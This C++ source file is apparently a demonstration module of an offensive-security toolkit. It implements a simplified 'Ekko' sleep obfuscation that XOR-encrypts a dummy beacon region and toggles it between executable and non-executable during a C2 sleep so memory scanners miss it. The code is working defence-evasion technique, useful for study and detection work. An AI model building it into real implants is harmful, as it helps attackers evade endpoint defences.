// Sleep Obfuscation (Ekko-lite) — MITRE T1027.011
//
// During a C2 sleep window, memory scanners look for RX regions containing
// beacon signatures. We defeat this by:
//   1. Before sleep: XOR-encrypt the beacon region
//   2. VirtualProtect RX -> RW (removes executable bit — scanner sees data)
//   3. Sleep via standard mechanism
//   4. After sleep: VirtualProtect RW -> RX, XOR-decrypt
//
// Full Ekko uses NtContinue + ROP gadgets to perform encrypt/decrypt steps
// via a single timer queue callback, so even the decrypt logic is invisible
// during sleep. This demonstrates the core principle.
//
// Reference: Austin Hudson (@C5pider) — Ekko, 2022

#include "common.h"
#include <cstring>

static void xor_buffer(BYTE* buf, SIZE_T len, BYTE key) {
    for (SIZE_T i = 0; i < len; ++i) buf[i] ^= key;
}

int cmd_sleep_obf(int argc, char** argv) {
    DWORD duration = 10;
    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--duration") == 0 && i + 1 < argc) {
            duration = static_cast<DWORD>(std::atoi(argv[++i]));
        } else if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera sleep --duration <seconds>\n");
            printf("  --duration  how long to sleep with obfuscation active (default 10)\n");
            return 0;
        }
    }

    const SIZE_T region_size = 0x1000;
    LPVOID beacon_region = VirtualAlloc(nullptr, region_size,
                                        MEM_COMMIT | MEM_RESERVE,
                                        PAGE_EXECUTE_READWRITE);
    if (!beacon_region) { ch_err("VirtualAlloc failed"); return 1; }

    // Populate with a representative beacon-like pattern
    BYTE pattern[] = { 0xE8, 0x00, 0x00, 0x00, 0x00,  // call $+5
                       0x5B,                          // pop rbx
                       0x48, 0x83, 0xC3, 0x10,        // add rbx, 16
                       0xFF, 0xE3 };                  // jmp rbx
    std::memcpy(beacon_region, pattern, sizeof(pattern));

    ch_info("Beacon region @ %p (RWX, %zu bytes)", beacon_region, region_size);
    ch_hex(beacon_region, 16, "before encrypt");

    const BYTE xor_key = 0xA7;
    DWORD old_protect = 0;

    ch_info("Encrypting region and switching RX -> RW...");
    xor_buffer(static_cast<BYTE*>(beacon_region), region_size, xor_key);
    VirtualProtect(beacon_region, region_size, PAGE_READWRITE, &old_protect);

    ch_hex(beacon_region, 16, " during sleep");
    ch_ok("Sleeping %lu seconds. During this window, region is non-executable encrypted data.",
          (unsigned long)duration);

    Sleep(duration * 1000);

    ch_info("Waking — switching RW -> RX and decrypting...");
    VirtualProtect(beacon_region, region_size, PAGE_EXECUTE_READ, &old_protect);
    xor_buffer(static_cast<BYTE*>(beacon_region), region_size, xor_key);

    FlushInstructionCache(GetCurrentProcess(), beacon_region, region_size);

    ch_hex(beacon_region, 16, "after wake");
    ch_ok("Sleep obfuscation cycle complete. Region is executable again.");
    ch_info("Real Ekko additionally spoofs the call stack so even the sleep call looks clean.");

    VirtualFree(beacon_region, 0, MEM_RELEASE);
    return 0;
}
